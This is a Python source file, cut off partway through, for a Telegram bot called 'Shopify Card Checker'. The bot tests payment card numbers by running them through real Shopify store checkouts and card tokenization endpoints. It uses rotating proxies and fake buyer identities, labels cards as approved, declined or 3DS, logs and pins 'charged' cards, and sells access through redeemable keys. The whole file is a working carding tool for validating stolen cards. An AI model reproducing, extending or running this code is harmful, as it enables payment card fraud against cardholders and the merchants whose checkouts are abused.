"""
Shopify Card Checker — Telegram Bot (Railway-ready)

ENV VARS
────────────────────────────────────────────
BOT_TOKEN         (required) token from @BotFather
ADMIN_IDS         (comma-separated) — REQUIRED: gates /key, sites, proxies
MSH_LIMIT         max cards per /msh run   (default 2000, 0 = unlimited)
MSH_CONCURRENCY   parallel checks           (default 10)
PIN_APPROVED      1 = auto-pin charged cards (default), 0 = off
PROXY_FAIL_STRIKES  transport fails before proxy banned from run (default 3)

Storage (point these at /data volume for persistence):
SITES_FILE        default sites.txt
PROXIES_FILE      default proxies.txt
KEYS_FILE         default keys.txt
USERS_FILE        default users.json
STATS_FILE        default stats.json
APPROVED_LOG      default approved.txt
"""

import os
import io
import re
import json
import random
import asyncio
import time
import traceback
from urllib.parse import urlparse

import httpx
from fake_useragent import UserAgent
from telegram import Update
from telegram.ext import (
    Application, CommandHandler, MessageHandler, filters, ContextTypes,
)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
ADMIN_IDS = set(int(x) for x in os.environ.get("ADMIN_IDS", "").replace(" ", "").split(",") if x)

SITES_FILE = os.environ.get("SITES_FILE", "sites.txt")
PROXIES_FILE = os.environ.get("PROXIES_FILE", "proxies.txt")
KEYS_FILE = os.environ.get("KEYS_FILE", "keys.txt")
USERS_FILE = os.environ.get("USERS_FILE", "users.json")
STATS_FILE = os.environ.get("STATS_FILE", "stats.json")
APPROVED_LOG = os.environ.get("APPROVED_LOG", "approved.txt")


def _int_env(name, default):
    try:
        return int(os.environ.get(name, str(default)))
    except ValueError:
        return default


MSH_LIMIT = _int_env("MSH_LIMIT", 2000)            # 0 = unlimited
MSH_CONCURRENCY = _int_env("MSH_CONCURRENCY", 10)
PIN_APPROVED = os.environ.get("PIN_APPROVED", "1") == "1"
PROXY_FAIL_STRIKES = _int_env("PROXY_FAIL_STRIKES", 3)

HELP_TEXT = (
    "⚡ Shopify Checker Bot\n\n"
    "🎫 Access\n"
    "• /redeem <key> — unlock checks\n"
    "• /myinfo — checks left & expiry\n\n"
    "🌐 Sites (admin)\n"
    "• /addsites — add many: inline, paste lines, or reply to .txt\n"
    "• /chksites — health check all sites (/chksites del removes dead)\n"
    "• /sites • /delsite <url|n>\n\n"
    "🕶 Proxies (admin)\n"
    "• /addpxys — add many: inline, paste lines, or reply to .txt\n"
    "• /chkpxys — health check (/chkpxys del removes dead)\n"
    "   formats: ip:port | user:pass@ip:port | http(s):// | socks5://\n\n"
    "💳 Checks\n"
    "• /sh cc|mm|yy|cvv [https://site.com]\n"
    "• /msh — reply to a .txt, or send .txt with /msh as caption\n"
    "   line: cc|mm|yy|cvv or cc|mm|yy|cvv|https://site.com\n\n"
    "👑 Admin\n"
    "• /key <checks> <days> .prefix Poriot-xxxxxxxxx\n"
    "• /keys • /delkey <key>\n\n"
    "📊 /stats\n\n"
    f"⚙️ limit={MSH_LIMIT or '∞'} conc={MSH_CONCURRENCY} pin={PIN_APPROVED}"
)


# ══════════════════════════════════════════════ file storage utils

def _load_lines(path: str) -> list:
    try:
        with open(path, "r", encoding="utf-8") as f:
            return [l.strip() for l in f if l.strip()]
    except Exception:
        return []


def _append_line(path: str, line: str):
    try:
        with open(path, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except Exception as e:
        print(f"⚠️ append {path}: {e}")


def _rewrite_lines(path: str, lines: list):
    try:
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(lines) + ("\n" if lines else ""))
    except Exception as e:
        print(f"⚠️ rewrite {path}: {e}")


def _atomic_write(path: str, text: str):
    try:
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            f.write(text)
        os.replace(tmp, path)
    except Exception as e:
        print(f"⚠️ write {path}: {e}")


class Store:
    """Plain-text backed list store (sites.txt / proxies.txt)."""

    def __init__(self, path: str, normalizer):
        self.path = path
        self.norm = normalizer
        self._items = [x for x in (self.norm(l) for l in _load_lines(path)) if x]

    def all(self) -> list:
        return list(self._items)

    def add(self, raw: str) -> bool:
        item = self.norm(raw)
        if not item or item in self._items:
            return False
        self._items.append(item)
        _append_line(self.path, item)
        return True

    def remove(self, item) -> bool:
        if item not in self._items:
            return False
        self._items.remove(item)
        _rewrite_lines(self.path, self._items)
        return True

    def __len__(self):
        return len(self._items)


class RotationBag:
    """Shuffled bag rotation: deals every item once per cycle, then reshuffles.
    Guarantees even distribution — no back-to-back repeats."""

    def __init__(self, items: list):
        self.source = list(items)
        self._bag = []

    def pick(self):
        if not self._bag:
            if not self.source:
                return None
            self._bag = list(self.source)
            random.shuffle(self._bag)
        return self._bag.pop()

    def remove(self, item):
        """Drop a dead item from rotation (auto-ban on failures)."""
        if item in self.source:
            self.source.remove(item)
        if item in self._bag:
            self._bag.remove(item)

    def __len__(self):
        return len(self.source)


def normalize_site(raw: str):
    raw = raw.strip().rstrip("/")
    if not raw:
        return None
    if not raw.startswith(("http://", "https://")):
        raw = "https://" + raw
    return raw


def normalize_proxy(raw: str):
    raw = raw.strip()
    if not raw:
        return None
    if "://" not in raw:
        raw = "http://" + raw
    return raw


SITES = Store(SITES_FILE, normalize_site)
PROXIES = Store(PROXIES_FILE, normalize_proxy)


def pick_site():
    s = SITES.all()
    return random.choice(s) if s else None


def pick_proxy():
    p = PROXIES.all()
    return random.choice(p) if p else None


def build_run_pickers():
    """Per-run rotation bags for /msh — every site/proxy used exactly once
    per cycle before any repeat. Falls back to plain choice for 0/1 items."""
    sites = SITES.all()
    proxies = PROXIES.all()

    site_bag = RotationBag(sites) if len(sites) > 1 else None
    proxy_bag = RotationBag(proxies) if len(proxies) > 1 else None

    def pick_site_for_run():
        if site_bag:
            return site_bag.pick()
        return pick_site()

    def pick_proxy_for_run():
        if proxy_bag:
            return proxy_bag.pick()
        return pick_proxy()

    return pick_site_for_run, pick_proxy_for_run, proxy_bag


# ---- stats ----

def _load_stats() -> dict:
    try:
        with open(STATS_FILE, "r") as f:
            d = json.load(f)
    except Exception:
        d = {}
    d.setdefault("totals", {})
    d.setdefault("total_checks", 0)
    return d


STATS = _load_stats()


def record_result(result: dict):
    STATS["total_checks"] += 1
    STATS["totals"][result["status"]] = STATS["totals"].get(result["status"], 0) + 1
    _atomic_write(STATS_FILE, json.dumps(STATS))


def log_approved(result: dict):
    _append_line(APPROVED_LOG,
                 f"{result['card']} | {result['site']} | {result['detail']} | "
                 f"{time.strftime('%Y-%m-%d %H:%M:%S')}")


# ══════════════════════════════════════════════ key system

KEY_ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"


def _load_keys() -> list:
    keys = []
    try:
        with open(KEYS_FILE, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if line:
                    try:
                        keys.append(json.loads(line))
                    except Exception:
                        pass
    except Exception:
        pass
    return keys


KEYS = _load_keys()


def _save_keys():
    _atomic_write(KEYS_FILE,
                  "\n".join(json.dumps(k) for k in KEYS) + ("\n" if KEYS else ""))


try:
    with open(USERS_FILE, "r") as f:
        USERS = json.load(f)
except Exception:
    USERS = {}


def _save_users():
    _atomic_write(USERS_FILE, json.dumps(USERS))


def gen_key(template: str) -> str:
    """'x'/'X' -> random char; everything else literal."""
    return "".join(random.choice(KEY_ALPHABET) if ch in ("x", "X") else ch
                  for ch in template)


def is_admin(uid: int) -> bool:
    return bool(ADMIN_IDS) and uid in ADMIN_IDS


def has_access(uid: int) -> bool:
    if is_admin(uid):
        return True
    u = USERS.get(str(uid))
    return bool(u) and time.time() < u["expires"] and u["checks"] > 0


def access_error(uid: int):
    """Reason message if no access, else None."""
    if is_admin(uid):
        return None
    u = USERS.get(str(uid))
    if not u:
        return "🔒 No plan. Get a key from the owner and use /redeem <key>."
    if time.time() >= u["expires"]:
        return "⌛ Your plan expired. /redeem a new key."
    if u["checks"] <= 0:
        return "🚫 You're out of checks. /redeem a new key."
    return None


def get_remaining(uid: int):
    if is_admin(uid):
        return float("inf")
    return USERS.get(str(uid), {}).get("checks", 0)


def consume_check(uid: int, status: str):
    """Burn one check — only definitive results (✅/❌/🔐) charge the user."""
    if is_admin(uid) or status not in ("APPROVED", "DECLINED", "3DS"):
        return
    u = USERS.get(str(uid))
    if u and u.get("checks", 0) > 0:
        u["checks"] -= 1
        _save_users()


# ══════════════════════════════════════════════ helpers

def find_between(s: str, start: str, end: str) -> str:
    try:
        if start in s and end in s:
            return s.split(start)[1].split(end)[0]
        return ""
    except Exception:
        return ""


def build_address(info: dict) -> dict:
    return {
        "address1": info["add1"], "address2": "", "city": info["city"],
        "countryCode": "US", "postalCode": str(info["zip"]), "company": "",
        "firstName": info["fname"], "lastName": info["lname"],
        "zoneCode": info["state_short"], "phone": info["phone"],
    }


def get_random_info() -> dict:
    addresses = [
        {"add1": "123 Main St",  "city": "Portland", "state_short": "ME", "zip": "04101"},
        {"add1": "456 Oak Ave",  "city": "Portland", "state_short": "ME", "zip": "04202"},
        {"add1": "789 Pine Rd",  "city": "Portland", "state_short": "ME", "zip": "04103"},
        {"add1": "321 Elm St",   "city": "Bangor",   "state_short": "ME", "zip": "04401"},
        {"add1": "654 Maple Dr", "city": "Lewiston", "state_short": "ME", "zip": "04240"},
    ]
    fname = random.choice(["John", "Emily", "Alex", "Sarah", "Michael", "Jessica", "David", "Lisa"])
    lname = random.choice(["Smith", "Johnson", "Williams", "Brown", "Garcia", "Miller", "Davis"])
    return {
        "fname": fname, "lname": lname,
        "email": f"{fname.lower()}.{lname.lower()}{random.randint(1, 999)}@gmail.com",
        "phone": random.choice([
            "2025550199", "3105551234", "4155559876", "6175550123",
            "9718081573", "2125559999", "7735551212", "4085556789",
        ]),
        **random.choice(addresses),
    }


def parse_line(text: str):
    """(cc, mon:int, year:int, cvv, site|None) or None."""
    text = text.strip()
    site = None
    m = re.search(r"https?://\S+", text)
    if m:
        site = normalize_site(m.group(0))
        text = text.replace(m.group(0), " ").strip()
    parts = [p.strip() for p in text.replace(" ", "").replace("-", "|").split("|")]
    if len(parts) != 4:
        return None
    cc, mon, year, cvv = parts
    try:
        mon, year = int(mon), int(year[-2:])
    except ValueError:
        return None
    if len(cc) < 12 or not cc.isdigit() or not cvv.isdigit():
        return None
    return cc, mon, year, cvv, site


def fmt_dur(sec: float) -> str:
    sec = int(sec)
    return f"{sec//3600:02d}:{(sec%3600)//60:02d}:{sec%60:02d}"


async def get_txt_content(msg):
    """Shared .txt reader: this message's document, or the replied-to document.
    Returns file text or None (not a .txt / unreadable)."""
    doc = None
    if msg.reply_to_message and msg.reply_to_message.document:
        doc = msg.reply_to_message.document
    elif msg.document:
        doc = msg.document
    if not doc or not (doc.file_name or "").lower().endswith(".txt"):
        return None
    try:
        tg_file = await doc.get_file()
        return (await tg_file.download_as_bytearray()).decode(errors="ignore")
    except Exception:
        return None


def add_sites_from_text(text: str):
    """Bulk add sites — accepts newline, comma and space separated."""
    added = dup = 0
    for token in re.split(r"[\n,\s]+", text):
        if not token:
            continue
        if SITES.add(token):
            added += 1
        else:
            dup += 1
    return added, dup


def add_proxies_from_text(text: str):
    """Bulk add proxies — accepts newline, comma and space separated."""
    added = dup = 0
    for token in re.split(r"[\n,\s]+", text):
        if not token:
            continue
        if PROXIES.add(token):
            added += 1
        else:
            dup += 1
    return added, dup


# ══════════════════════════════════════════════ core check

async def check_card(site: str, cc: str, mon: int, year: int, cvv: str,
                     proxy=None, progress=None) -> dict:
    card_str = f"{cc}|{mon:02d}|{year:02d}|{cvv}"
    base = {"card": card_str, "site": site, "proxy": proxy, "transport_fail": False}

    async def say(text):
        if progress:
            try:
                await progress(text)
            except Exception:
                pass

    ua = UserAgent().random
    info = get_random_info()
    addr = build_address(info)

    kw = {"follow_redirects": True, "timeout": 30.0}
    if proxy:
        kw["proxy"] = proxy

    async with httpx.AsyncClient(**kw) as s:
        try:
            headers = {
                "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "accept-language": "en-US,en;q=0.6",
                "user-agent": ua,
            }

            await say("🔎 Product...")
            r = await s.get(site + "/products.json", headers=headers)
            product = r.json()["products"][0]
            product_handle = product["handle"]
            variant_id = product["variants"][0]["id"]
            price = product["variants"][0]["price"]

            await say(f"🛒 {product['title']} — ${price}")
            await s.get(f"{site}/products/{product_handle}", headers=headers)
            headers["user-agent"] = UserAgent().random
            await s.get(site + "/cart.js", headers=headers)

            r = await s.post(site + "/cart/add.js", headers=headers,
                             data={"id": str(variant_id), "quantity": "1",
                                   "form_type": "product"})
            if r.status_code != 200:
                return {**base, "status": "ERROR",
                        "detail": f"Add to cart HTTP {r.status_code}"}

            cart = (await s.get(f"{site}/cart.js", headers=headers)).json()
            token = cart.get("token")
            if not token:
                return {**base, "status": "ERROR", "detail": "No cart token"}

            await say("🔑 Session...")
            ck_headers = {
                "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "content-type": "application/x-www-form-urlencoded",
                "origin": site, "referer": f"{site}/cart",
                "upgrade-insecure-requests": "1",
                "user-agent": headers["user-agent"],
            }
            await s.get(f"{site}/checkout", headers=ck_headers)
            cr = await s.post(f"{site}/cart", headers=ck_headers,
                              data={"checkout": "", "updates[]": "1"})
            body = cr.text

            m = re.search(r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"', body)
            if not m:
                return {**base, "status": "ERROR", "detail": "No checkout session token"}
            session_token = m.group(1)
            queue_token = find_between(body, "queueToken&quot;:&quot;", "&quot;")
            stable_id = find_between(body, "stableId&quot;:&quot;", "&quot;")
            pay_ident = find_between(body, "paymentMethodIdentifier&quot;:&quot;", "&quot;")

            await say("💳 Tokenizing...")
            sessionid = None
            json_data = {
                "credit_card": {
                    "number": cc, "month": mon, "year": year,
                    "verification_value": cvv,
                    "name": f"{info['fname']} {info['lname']}",
                },
                "payment_session_scope": urlparse(site).netloc,
            }
            for endpoint in ("https://deposit.us.shopifycs.com/sessions",
                            "https://checkout.pci.shopifyinc.com/sessions",
                            "https://checkout.shopifycs.com/sessions"):
                try:
                    r = await s.post(endpoint, headers={
                        "accept": "application/json",
                        "content-type": "application/json",
                        "origin": "https://checkout.shopifycs.com",
                        "referer": "https://checkout.shopifycs.com/",
                        "user-agent": ua,
                    }, json=json_data)
                    if r.status_code == 200 and r.json().get("id"):
                        sessionid = r.json()["id"]
                        break
                except Exception:
                    continue
            if not sessionid:
                return {**base, "status": "ERROR", "detail": "Tokenization failed"}

            await say("💸 Submitting...")
            graphql_url = f"{site}/checkouts/unstable/graphql"
            gql_headers = {
                "accept": "application/json",
                "accept-language": "en-US,en;q=0.9",
                "content-type": "application/json",
                "origin": site, "referer": f"{site}/",
                "user-agent": ua,
                "x-checkout-one-session-token": session_token,
                "x-checkout-web-deploy-stage": "production",
                "x-checkout-web-server-handling": "fast",
                "x-checkout-web-source-id": token,
            }
            page_id = (f"{random.randint(10**7, 10**8-1):08x}-{random.randint(1000,9999):04X}-"
                      f"{random.randint(1000,9999):04X}-{random.randint(1000,9999):04X}-"
                      f"{random.randint(10**11, 10**12-1):012X}")

            payload = {
                "query": "mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}...on SubmitFailed{reason __typename}...on SubmitRejected{errors{...on NegotiationError{code localizedMessage __typename}__typename}__typename}...on Throttled{pollAfter pollUrl queueToken __typename}...on CheckpointDenied{redirectUrl __typename}...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id __typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}",
                "variables": {
                    "input": {
                        "checkpointData": None,
                        "sessionInput": {"sessionToken": session_token},
                        "queueToken": queue_token,
                        "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                        "delivery": {
                            "deliveryLines": [{
                                "selectedDeliveryStrategy": {
                                    "deliveryStrategyMatchingConditions": {
                                        "estimatedTimeInTransit": {"any": True},
                                        "shipments": {"any": True},
                                    },
                                    "options": {},
                                },
                                "targetMerchandiseLines": {"lines": [{"stableId": stable_id}]},
                                "destination": {"streetAddress": addr},
                                "deliveryMethodTypes": ["SHIPPING"],
                                "expectedTotalPrice": {"any": True},
                                "destinationChanged": True,
                            }],
                            "noDeliveryRequired": [],
                            "useProgressiveRates": False,
                            "prefetchShippingRatesStrategy": None,
                        },
                        "merchandise": {
                            "merchandiseLines": [{
                                "stableId": stable_id,
                                "merchandise": {
                                    "productVariantReference": {
                                        "id": f"gid://shopify/ProductVariantMerchandise/{variant_id}",
                                        "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                                        "properties": [], "sellingPlanId": None,
                                        "sellingPlanDigest": None,
                                    },
                                },
                                "quantity": {"items": {"value": 1}},
                                "expectedTotalPrice": {"any": True},
                                "lineComponentsSource": None,
                                "lineComponents": [],
                            }],
                        },
                        "payment": {
                            "totalAmount": {"any": True},
                            "paymentLines": [{
                                "paymentMethod": {
                                    "directPaymentMethod": {
                                        "paymentMethodIdentifier": pay_ident,
                                        "sessionId": sessionid,
                                        "billingAddress": addr,
                                        "cardSource": None,
                                    },
                                },
                                "amount": {"any": True},
                                "dueAt": None,
                            }],
                            "billingAddress": addr,
                        },
                        "buyerIdentity": {
                            "buyerIdentity": {"presentmentCurrency": "USD", "countryCode": "US"},
                            "contactInfoV2": {"emailOrSms": {"value": info["email"],
                                                             "emailOrSmsChanged": False}},
                            "marketingConsent": [{"email": {"value": info["email"]}}],
                            "shopPayOptInPhone": {"countryCode": "US"},
                        },
                        "tip": {"tipLines": []},
                        "taxes": {
                            "proposedAllocations": None,
                            "proposedTotalAmount": {"value": {"amount": "0", "currencyCode": "USD"}},
                            "proposedTotalIncludedAmount": None,
                            "proposedMixedStateTotalAmount": None,
                            "proposedExemptions": [],
                        },
                        "note": {"message": None, "customAttributes": []},
                        "localizationExtension": {"fields": []},
                        "nonNegotiableTerms": None,
                        "scriptFingerprint": {
                            "signature": None, "signatureUuid": None,
                            "lineItemScriptChanges": [], "paymentScriptChanges": [],
                            "shippingScriptChanges": [],
                        },
                        "optionalDuties": {"buyerRefusesDuties": False},
                    },
                    "attemptToken": f"{token}-{random.random()}",
                    "metafields": [],
                    "analytics": {"requestUrl": f"{site}/checkouts/cn/{token}",
                                  "pageId": page_id},
                },
                "operationName": "SubmitForCompletion",
            }

            r = await s.post(graphql_url, headers=gql_headers, json=payload)
            if r.status_code != 200:
                return {**base, "status": "ERROR", "detail": f"GraphQL HTTP {r.status_code}"}

            result = r.json().get("data", {}).get("submitForCompletion", {})
            if result.get("reason"):
                return {**base, "status": "DECLINED", "detail": result["reason"]}

            receipt = result.get("receipt") or {}
            receipt_id = receipt.get("id")

            if receipt_id:
                await say("⏳ Gateway...")
                poll = {
                    "query": "query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl orderIdentity{buyerIdentifier id __typename}__typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}__typename}__typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}",
                    "variables": {"receiptId": receipt_id, "sessionToken": session_token},
                    "operationName": "PollForReceipt",
                }
                for _ in range(10):
                    await asyncio.sleep(3)
                    pr = await s.post(graphql_url, headers=gql_headers, json=poll)
                    if pr.status_code != 200:
                        continue
                    rec = pr.json().get("data", {}).get("receipt", {})
                    t = rec.get("__typename")
                    if t == "ProcessedReceipt" or "orderIdentity" in rec:
                        oid = rec.get("orderIdentity", {}).get("id", "N/A")
                        return {**base, "status": "APPROVED",
                                "detail": f"Order {oid} | ${price}"}
                    if t == "ActionRequiredReceipt":
                        return {**base, "status": "3DS", "detail": "Approved, 3DS required"}
                    if t == "FailedReceipt":
                        err = rec.get("processingError") or {}
                        return {**base, "status": "DECLINED",
                                "detail": f"{err.get('code','UNKNOWN')}: {err.get('messageUntranslated','')}"}
                return {**base, "status": "TIMEOUT", "detail": "Gateway timeout"}

            return {**base, "status": "ERROR",
                    "detail": "No receipt: " + json.dumps(result)[:200]}

        except httpx.TransportError as e:
            # proxy/connection-level failure — lets /msh auto-ban the proxy
            return {**base, "status": "ERROR", "transport_fail": True,
                    "detail": f"conn: {str(e)[:120]}"}
        except Exception as e:
            traceback.print_exc()
            return {**base, "status": "ERROR", "detail": str(e)[:200]}


RESULT_EMOJI = {"APPROVED": "✅", "DECLINED": "❌", "3DS": "🔐",
                "TIMEOUT": "⏱", "ERROR": "⚠️"}
CHARGED_STATUSES = ("APPROVED",)   # statuses that get pinned + logged


def result_to_line(r: dict) -> str:
    host = urlparse(r.get("site") or "").netloc or "?"
    return f"{RESULT_EMOJI.get(r['status'],'❓')} {r.get('card','?')} [{host}] {r.get('detail','')}"


async def edit_safely(msg, text, parse_mode=None):
    try:
        await msg.edit_text(text, parse_mode=parse_mode)
    except Exception:
        pass


async def announce_and_pin(bot, chat_id, result: dict):
    txt = (f"📌 CHARGED ✅\n💳 {result['card']}\n🌐 {result['site']}\n"
           f"ℹ️ {result['detail']}\n🕐 {time.strftime('%Y-%m-%d %H:%M:%S')}")
    try:
        m = await bot.send_message(chat_id, txt, disable_notification=True)
        if PIN_APPROVED:
            await bot.pin_chat_message(chat_id, m.message_id,
                                       disable_notification=True)
    except Exception as e:
        print(f"⚠️ pin failed: {e}")


# ══════════════════════════════════════════════ guards

def busy_guard(f):
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE):
        if context.user_data.get("busy"):
            await update.message.reply_text("⏳ A check is already running for you.")
            return
        context.user_data["busy"] = True
        try:
            await f(update, context)
        finally:
            context.user_data["busy"] = False
    return wrapper


# ══════════════════════════════════════════════ key commands

async def cmd_key(update, context):
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text("⛔ Admin only.")

    args = context.args or []
    if len(args) < 2:
        return await update.message.reply_text(
            "Usage: /key <checks> <days> .prefix Poriot-xxxxxxxxx\n"
            "  checks = card checks the key grants\n"
            "  days   = validity after redeem\n"
            "  .prefix optional — x/X become random chars")

    try:
        uses, days = int(args[0]), int(args[1])
    except ValueError:
        return await update.message.reply_text("❌ <checks> and <days> must be numbers.")
    if uses < 1 or days < 1:
        return await update.message.reply_text("❌ Values must be ≥ 1.")

    template = "x-XXXXXXXX-XXXXXX"
    rest = " ".join(args[2:]).strip()
    if rest.lower().startswith(".prefix"):
        t = rest[len(".prefix"):].strip()
        if t:
            template = t

    key = gen_key(template)
    while any(k["key"] == key for k in KEYS):
        key = gen_key(template)

    KEYS.append({"key": key, "uses": uses, "days": days,
                 "redeemed_by": None, "redeemed_at": None})
    _save_keys()

    await update.message.reply_text(
        f"🎟 New key generated\n\n`{key}`\n\n"
        f"💳 {uses} checks | ⏳ {days} days (starts on redeem)\n"
        f"User command: `/redeem {key}`",
        parse_mode="Markdown")


async def cmd_keys(update, context):
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text("⛔ Admin only.")
    if not KEYS:
        return await update.message.reply_text("No keys yet. /key <checks> <days>")
    lines = []
    for k in KEYS:
        state = "— FREE" if not k["redeemed_by"] else f"used by {k['redeemed_by']}"
        lines.append(f"🎟 `{k['key']}` | {k['uses']}ck/{k['days']}d | {state}")
    text = f"Keys ({len(KEYS)}):\n" + "\n".join(lines)
    if len(text) > 4000:
        buf = io.BytesIO(text.encode())
        buf.name = "keys.txt"
        return await update.message.reply_document(buf, caption=f"🎟 {len(KEYS)} keys")
    await update.message.reply_text(text)


async def cmd_delkey(update, context):
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text("⛔ Admin only.")
    raw = " ".join(context.args or []).strip()
    if not raw:
        return await update.message.reply_text("Usage: /delkey <key>")
    for k in KEYS:
        if k["key"] == raw:
            KEYS.remove(k)
            _save_keys()
            return await update.message.reply_text(f"🗑 Deleted key `{raw}`")
    await update.message.reply_text("⚠️ Key not found.")


async def cmd_redeem(update, context):
    raw = " ".join(context.args or []).strip()
    if not raw:
        return await update.message.reply_text("Usage: /redeem <key>")
    uid = update.effective_user.id

    entry = next((k for k in KEYS if k["key"] == raw), None)
    if not entry:
        return await update.message.reply_text("❌ Invalid key.")
    if entry["redeemed_by"] is not None:
        return await update.message.reply_text("❌ Key already used.")

    now = time.time()
    u = USERS.get(str(uid))

    if u and now < u["expires"]:
        # active plan: stack checks, extend expiry
        u["checks"] += entry["uses"]
        u["expires"] = max(u["expires"], now + entry["days"] * 86400)
    else:
        USERS[str(uid)] = u = {
            "checks": entry["uses"],
            "expires": now + entry["days"] * 86400,
            "keys": [],
        }
    u.setdefault("keys", []).append(raw)

    entry["redeemed_by"] = uid
    entry["redeemed_at"] = int(now)
    _save_keys()
    _save_users()

    exp_str = time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime(u["expires"]))
    await update.message.reply_text(
        f"✅ Key redeemed!\n💳 Checks: {u['checks']}\n"
        f"⏳ Valid until: {exp_str}\n\nYou can now use /sh and /msh.")


async def cmd_myinfo(update, context):
    uid = update.effective_user.id
    if is_admin(uid):
        return await update.message.reply_text("👑 Admin — unlimited.")
    u = USERS.get(str(uid))
    if not u:
        return await update.message.reply_text("🔒 No plan. /redeem <key>")
    exp_str = time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime(u["expires"]))
    if time.time() >= u["expires"]:
        return await update.message.reply_text(f"⌛ Plan expired on {exp_str}. /redeem a new key.")
    await update.message.reply_text(f"💳 Checks left: {u['checks']}\n⏳ Expires: {exp_str}")


# ══════════════════════════════════════════════ site commands (admin)

async def cmd_addsite(update, context):
    """Single-site legacy command (kept for compatibility)."""
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text("⛔ Admin only.")
    site = normalize_site(" ".join(context.args or []).strip())
    if not site:
        return await update.message.reply_text("Usage: /addsite https://site.com\nBulk: /addsites")
    if SITES.add(site):
        await update.message.reply_text(f"✅ Site added ({len(SITES)} total):\n{site}")
    else:
        await update.message.reply_text("⚠️ Already in sites.txt.")


async def cmd_addsites(update, context):
    """Bulk add sites — 3 input modes:
    1) /addsites url1 url2 ...  (space/comma separated)
    2) bare /addsites → next message processed line by line
    3) reply to a .txt with /addsites, or upload .txt with caption"""
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text("⛔ Admin only.")
    msg = update.message

    # mode 3: .txt source
    content = await get_txt_content(msg)
    if content is not None:
        added, dup = add_sites_from_text(content)
        text = f"✅ Added {added} sites ({len(SITES)} total in {SITES_FILE})."
        if dup:
            text += f"\n⚠️ {dup} duplicates/invalid skipped."
        await msg.reply_text(text + f"\n\n/sites to view, /chksites to health-check.")
        return

    # mode 1: inline args
    raw = " ".join(context.args or []).strip()
    if raw:
        added, dup = add_sites_from_text(raw)
        text = f"✅ Added {added} sites ({len(SITES)} total in {SITES_FILE})."
        if dup:
            text += f"\n⚠️ {dup} duplicates/invalid skipped."
        await msg.reply_text(text + f"\n\n/sites to view, /chksites to health-check.")
        return

    # mode 2: prompt for the next message
    context.user_data["awaiting"] = "sites"
    await msg.reply_text(
        "🌐 Send the sites now — *one per line* (comma/space separated also works),\n"
        "or upload a `.txt` file with them.\n\n"
        "_(Send any other command to cancel)_",
        parse_mode="Markdown")


async def cmd_delsite(update, context):
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text("⛔ Admin only.")
    raw = " ".join(context.args or []).strip()
    if not raw:
        return await update.message.reply_text("Usage: /delsite https://site.com (or /delsite 2)")
    if raw.isdigit():
        i = int(raw) - 1
        items = SITES.all()
        if 0 <= i < len(items):
            removed = items[i]
            SITES.remove(removed)
            return await update.message.reply_text(f"🗑 Removed: {removed}")
        return await update.message.reply_text("⚠️ Invalid index. /sites")
    site = normalize_site(raw)
    if site and SITES.remove(site):
        return await update.message.reply_text(f"🗑 Removed: {site}")
    await update.message.reply_text("⚠️ Not found. /sites")


async def cmd_sites(update, context):
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text("⛔ Admin only.")
    items = SITES.all()
    if not items:
        return await update.message.reply_text(f"No sites. /addsites (stored in {SITES_FILE})")
    lines = "\n".join(f"{i+1}. {s}" for i, s in enumerate(items))
    if len(lines) > 4000:
        buf = io.BytesIO(lines.encode())
        buf.name = SITES_FILE
        return await update.message.reply_document(buf, caption=f"🌐 {len(items)} sites")
    await update.message.reply_text(f"🌐 Sites ({len(items)}):\n{lines}")


async def check_one_site(site: str):
    """Health check a site: hit /products.json directly (no proxy)."""
    t0 = time.monotonic()
    try:
        async with httpx.AsyncClient(timeout=15.0, follow_redirects=True) as c:
            r = await c.get(site + "/products.json",
                            headers={"user-agent": UserAgent().random,
                                     "accept": "application/json"})
            ms = int((time.monotonic() - t0) * 1000)
            if r.status_code == 200:
                try:
                    n = len(r.json().get("products", []))
                except Exception:
                    n = 0
                if n == 0:
                    return site, False, "empty products.json", ms
                return site, True, f"{n} products", ms
            return site, False, f"HTTP {r.status_code}", None
    except Exception as e:
        return site, False, str(e)[:60], None


async def cmd_chksites(update, context):
    """Health-check ALL sites. /chksites del also removes dead ones."""
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text("⛔ Admin only.")
    items = SITES.all()
    if not items:
